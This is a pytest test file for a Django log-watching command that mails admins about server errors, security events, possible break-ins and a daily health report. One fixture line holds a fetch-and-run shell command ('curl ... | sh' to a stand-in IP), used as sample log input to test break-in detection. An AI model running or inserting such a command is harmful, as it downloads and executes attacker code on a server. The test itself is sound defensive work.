"""``watch_log``: a mail on trouble, one an hour while it lasts, and a report every day."""

import os
import shutil
import subprocess
from collections.abc import Callable, Iterable
from datetime import UTC, datetime, timedelta
from io import StringIO
from pathlib import Path
from smtplib import SMTPException
from typing import Any

import pytest
from django.core import mail
from django.core.management import call_command
from django.db import OperationalError
from django.test import Client
from django.utils import timezone
from pytest_django import Settings

from apps.accounts.models import User
from apps.apartments.models import Apartment
from config import ops_mail, server_state
from config.management.commands import watch_log

ERROR = "Traceback (most recent call last):"
FAILED = "flatflow-prod-deliver.service: Failed with result 'exit-code'."
CLOSED = "Security: sign-up limit of the server hit from 203.0.113.7"
LIMIT = "Security: rate limit (link) hit by 0a1b2c3d4e5f from 203.0.113.7"
TOKEN = "Security: unknown, used or expired link token (LOGIN/INVITE)"
GOOGLE = "Security: Google login refused (state)"
BOT = "Security: captcha refused (invalid-input-response)"
UNCHECKED = "Security: captcha not checked (invalid-input-secret)"
FLOOD = "Security: request limit hit from 203.0.113.7"
PROGRAM = "Security: the web process tried to start a program: (b'curl http://203.0.113.7/x | sh',)"
KILLED = "[2026-12-24 12:11:00 +0100] [7] [CRITICAL] WORKER TIMEOUT (pid:9)"
# Nothing to write about; the last three carry what a visitor has sent
NORMAL = [
    "Demo copy 7 started",
    "Internal Server Error: /api/apartments/1/",  # its traceback is what counts
    "Forbidden (CSRF cookie not set.): /wp-login.php",
    "Not Found: /Traceback (most recent call last):",
    "[2026-12-24 12:11:00 +0100] [7] [WARNING] Invalid request from ip=::1: 'GET a] [CRITICAL] x'",
]


class Log(dict[str, list[str]]):
    """The lines of the server log by their time ("12:15")."""

    told: list[str]  # when the command itself has written that a mail went out


def server(monkeypatch: pytest.MonkeyPatch, **state: Any) -> None:
    """What the checks of ``server_state`` find."""
    for check, found in state.items():
        monkeypatch.setattr(server_state, check, lambda *args, found=found: found)


@pytest.fixture
def log(monkeypatch: pytest.MonkeyPatch, make_user: Callable[..., User]) -> Log:
    make_user("jacek@example.com", "Jacek", is_superuser=True)
    lines = Log()
    lines.told = []

    def read(
        service: str, start: datetime, end: datetime, tasks: Iterable[str] = watch_log.TASKS
    ) -> list[str]:
        assert service == "flatflow-prod"

        def seen(at: str) -> bool:
            hour, minute = map(int, at.split(":"))
            return start <= end.replace(hour=hour, minute=minute, second=0) < end

        own = [f"{watch_log.TOLD}1 superuser(s)" for at in lines.told if seen(at)]
        if list(tasks) == [watch_log.WATCH]:
            return own
        return own + [line for at, group in lines.items() if seen(at) for line in group]

    monkeypatch.setattr(watch_log, "read_log", read)
    # A server where all is well
    server(monkeypatch, changed_files=[], crontab_entries=0, free_space=40, known_holes=[])
    return lines


@pytest.fixture
def clock(monkeypatch: pytest.MonkeyPatch) -> Callable[[str], None]:
    today = timezone.localtime()

    def set_to(at: str) -> None:
        hour, minute = map(int, at.split(":"))
        now = today.replace(hour=hour, minute=minute, second=3, microsecond=0)
        monkeypatch.setattr(timezone, "localtime", lambda *args: args[0] if args else now)

    set_to("12:20")
    return set_to


def watch(**options: Any) -> str:
    out = StringIO()
    call_command("watch_log", service="flatflow-prod", stdout=out, **options)
    return out.getvalue()


@pytest.mark.usefixtures("clock")
@pytest.mark.parametrize(
    ("lines", "told"),
    [
        ([*NORMAL, *[TOKEN] * 39], None),
        ([*NORMAL, ERROR], "- błędy serwera (wpisy w logu): 1"),
        ([KILLED], "- błędy serwera (wpisy w logu): 1"),
        ([FAILED], "- nieudane zadania w tle (przypomnienia, wysyłka, kopia): 1"),
        ([CLOSED], "- rejestracja albo demo zamknięte przez limit całego serwera: 1"),
        ([LIMIT] * 32 + [TOKEN] * 6 + [GOOGLE] * 2, "linki i kody z maili, Google): 8"),
        (
            [UNCHECKED],
            "Cloudflare nie sprawdza robotów (powód w logu; README, „Serwer”, krok 11): 1",
        ),
        ([BOT] * 40, "- rejestracje zatrzymane jako roboty (Cloudflare): 40"),
        ([FLOOD] * 40, "- fale zapytań z jednego adresu, zatrzymane do końca minuty: 40"),
    ],
)
def test_it_writes_only_when_something_is_wrong(
    log: Log, lines: list[str], told: str | None
) -> None:
    log["11:25"] = lines
    log["11:15"] = [ERROR]  # more than an hour ago: the runs before have dealt with it
    done = watch()
    assert len(mail.outbox) == (0 if told is None else 1)
    assert done.startswith(watch_log.TOLD) == (told is not None)
    if told is not None:
        message = mail.outbox[0]
        assert message.to == ["jacek@example.com"]
        assert message.subject == "Mieszkownik: coś się dzieje na serwerze (11:20–12:20)"  # noqa: RUF001
        body = str(message.body)
        assert told in body
        assert "203.0.113.7" not in body  # addresses stay in the log
        assert "ALLOW_PUBLIC_SIGNUP=False" in body
        # Not an hour of the clock: the server may live in another time zone than the application
        start = timezone.localtime() - watch_log.HOUR
        assert f"journalctl --user -u 'flatflow-prod*' --since @{start.timestamp():.0f} |" in body


@pytest.mark.usefixtures("clock")
def test_traces_of_a_break_in_have_a_mail_of_their_own(
    log: Log, monkeypatch: pytest.MonkeyPatch
) -> None:
    def mails(**options: Any) -> list[str]:
        watch(**options)
        watch(daily=True)
        texts = [f"{message.subject}\n{message.body}" for message in mail.outbox]
        mail.outbox.clear()
        return texts

    many = [f"/cytrus/mieszkownik/backend/{i:02}.py" for i in range(25)]
    log["12:15"] = [PROGRAM]
    for state, told in (
        ({}, "- strona próbowała uruchomić na serwerze program, czego nigdy nie robi: 1"),
        ({"crontab_entries": 2}, "- wpisy w crontabie, choć aplikacja go nie używa: 2"),
        ({"changed_files": many}, f"- pliki zmienione poza deployem: 25\n    {many[0]}\n"),
    ):
        server(monkeypatch, **state)
        alert, report = mails()
        assert alert.startswith("Mieszkownik: możliwe włamanie, sprawdź (11:20–12:20)")  # noqa: RUF001
        assert report.startswith("Mieszkownik: działa, ale coś wymaga uwagi")
        for text in (alert, report):
            assert told in text
            assert "README" in text and "„Gdy ktoś się włamał”" in text
            assert "203.0.113.7" not in text  # what the intruder typed stays in the log
        assert "ALLOW_PUBLIC_SIGNUP" not in alert  # the advice for an attack from outside
        log.clear()
        server(monkeypatch, crontab_entries=0, changed_files=[])
    assert many[19] in alert and many[20] not in alert
    assert len(mails()) == 1  # nothing found: the daily report only


@pytest.mark.usefixtures("clock")
def test_a_full_disk_is_told(log: Log, monkeypatch: pytest.MonkeyPatch) -> None:
    server(monkeypatch, free_space=5)
    assert not watch()
    server(monkeypatch, free_space=4)
    assert watch()
    assert "- kończy się miejsce na dysku, wolne 4%" in str(mail.outbox[0].body)
    log["12:15"] = ["Reminders sent: 0"]
    watch(daily=True)
    assert "- wolne miejsce na dysku: 4% – UWAGA, mało" in str(mail.outbox[1].body)  # noqa: RUF001


def test_a_long_attack_is_told_once_an_hour(log: Log, clock: Callable[[str], None]) -> None:
    log.update({"12:15": [ERROR], "12:35": [ERROR]})
    sent = []
    for at in ("12:20", "12:30", "12:40", "13:10", "13:20", "13:30", "14:30"):
        clock(at)
        if watch():
            log.told.append(at)
            sent.append(at)
    assert sent == ["12:20", "13:20"]  # the error of 12:35 is told as well, but later


@pytest.mark.usefixtures("clock")
def test_a_mail_that_did_not_go_out_is_tried_again(
    log: Log, monkeypatch: pytest.MonkeyPatch
) -> None:
    def refuse(*args: Any, **kwargs: Any) -> None:
        raise SMTPException("try later")

    log["12:15"] = [ERROR]
    with monkeypatch.context() as patch, pytest.raises(SMTPException):
        patch.setattr(ops_mail, "send_mail", refuse)
        watch()
    assert watch()
    assert len(mail.outbox) == 1


def test_codes_from_mails_count_as_links() -> None:
    lines = [
        "Security: login code without a mail waiting for it",
        "Security: wrong login code for user 7",
        "Security: approval code without a mail waiting for it",
        "Security: wrong approval code for user 7",
        "Security: link token of the inactive or changed user 7",
        TOKEN,
    ]
    assert watch_log.count(lines) == {"links": 6}


def test_it_reads_the_log_line_by_line(monkeypatch: pytest.MonkeyPatch) -> None:
    """A line break of another kind, sent by a visitor, does not start a line of its own."""
    asked: list[list[str]] = []

    def run(command: list[str], **options: Any) -> subprocess.CompletedProcess[bytes]:
        asked.append(command)
        text = f"Not Found: /\x85{ERROR}\u2028{ERROR}\x0b{ERROR}\n{TOKEN}\n"
        return subprocess.CompletedProcess(command, 0, text.encode() + b"\xff\n", b"")

    monkeypatch.setattr(shutil, "which", lambda name: f"/usr/bin/{name}")
    monkeypatch.setattr(subprocess, "run", run)
    end = datetime(2026, 12, 24, 12, 20, tzinfo=UTC)
    lines = watch_log.read_log("flatflow-prod", end - watch_log.HOUR, end, [watch_log.WATCH])
    assert watch_log.count(lines) == {"links": 1}
    assert asked[0][1:] == [
        *("--user", "--quiet", "--output=cat"),
        *("--since=@1798111200", "--until=@1798114800"),
        "--user-unit=flatflow-prod-watch",
    ]


@pytest.mark.usefixtures("clock")
def test_the_news_come_also_when_the_database_is_down(
    log: Log, monkeypatch: pytest.MonkeyPatch, settings: Settings
) -> None:
    def down(*args: Any, **kwargs: Any) -> None:
        raise OperationalError("connection refused")

    log["12:15"] = [ERROR]
    monkeypatch.setattr(User.objects, "filter", down)
    watch()
    assert mail.outbox[0].to == [settings.CONTACT_EMAIL]


@pytest.mark.usefixtures("clock")
def test_the_daily_report_always_comes(
    log: Log,
    make_user: Callable[..., User],
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    monkeypatch.setenv("BACKUP_DIR", str(tmp_path))
    make_user("ola@example.com", "Ola")
    watch(daily=True)
    # An empty log means that nobody watches: the timers alone write to it all the time
    assert "- UWAGA: log serwera jest pusty" in str(mail.outbox.pop().body)

    log["12:15"] = ["Reminders sent: 0"]
    waiting = server_state.Hole("pillow 13.0.0", "GHSA-x", fixable=False)
    outdated = server_state.Hole("django 6.1.4", "PYSEC-2026-1", fixable=True)
    server(monkeypatch, known_holes=[outdated, waiting])
    watch(daily=True)
    first = mail.outbox[0]
    assert (
        "- paczki ze znaną luką: UWAGA, 2\n    django 6.1.4: PYSEC-2026-1\n"
        "    pillow 13.0.0: GHSA-x (poprawki jeszcze nie ma)\n  Lokalnie: bash scripts/setup_dev.sh"
    ) in str(first.body)
    assert first.subject == "Mieszkownik: działa, ale coś wymaga uwagi"
    assert "log serwera jest pusty" not in str(first.body)
    assert "- ostatnia kopia bazy: brak – UWAGA" in str(first.body)  # noqa: RUF001
    assert "- nowe konta: 2 (jeszcze bez logowania: 1)" in str(first.body)

    dump = tmp_path / "db-20261224-033000.dump"
    dump.touch()
    night = (timezone.localtime() - timedelta(hours=9)).timestamp()
    os.utime(dump, (night, night))
    User.objects.update(preferred_language="en")
    # A hole that nobody has fixed yet is no news every day
    for holes, told in (
        (None, "could not be checked (osv.dev)"),
        ([], "none"),
        ([waiting], "1\n    pillow 13.0.0: GHSA-x (no fix yet)"),
    ):
        server(monkeypatch, known_holes=holes)
        watch(daily=True)
        report = mail.outbox[-1]
        assert report.subject == "Mieszkownik: everything works"
        assert "ATTENTION" not in str(report.body)
        assert f"- packages with a known vulnerability: {told}\n" in str(report.body)
        assert "- free disk space: 40%\n" in str(report.body)


def test_probing_other_peoples_data_leaves_a_trace(
    apartment: Apartment,
    make_user: Callable[..., User],
    api: Callable[[User], Client],
    caplog: pytest.LogCaptureFixture,
) -> None:
    """The line ``watch_log`` counts: the route and the user, nothing the visitor has typed."""
    ola = make_user("ola@example.com")
    assert api(ola).get(f"/api/apartments/{apartment.pk}/").status_code == 404
    lines = [record.getMessage() for record in caplog.records]
    assert lines == [
        f"Security: refused GET api/apartments/<apartment_id>/ (not_found) to user {ola.pk}"
    ]
    assert watch_log.count(lines) == {"refused": 1}
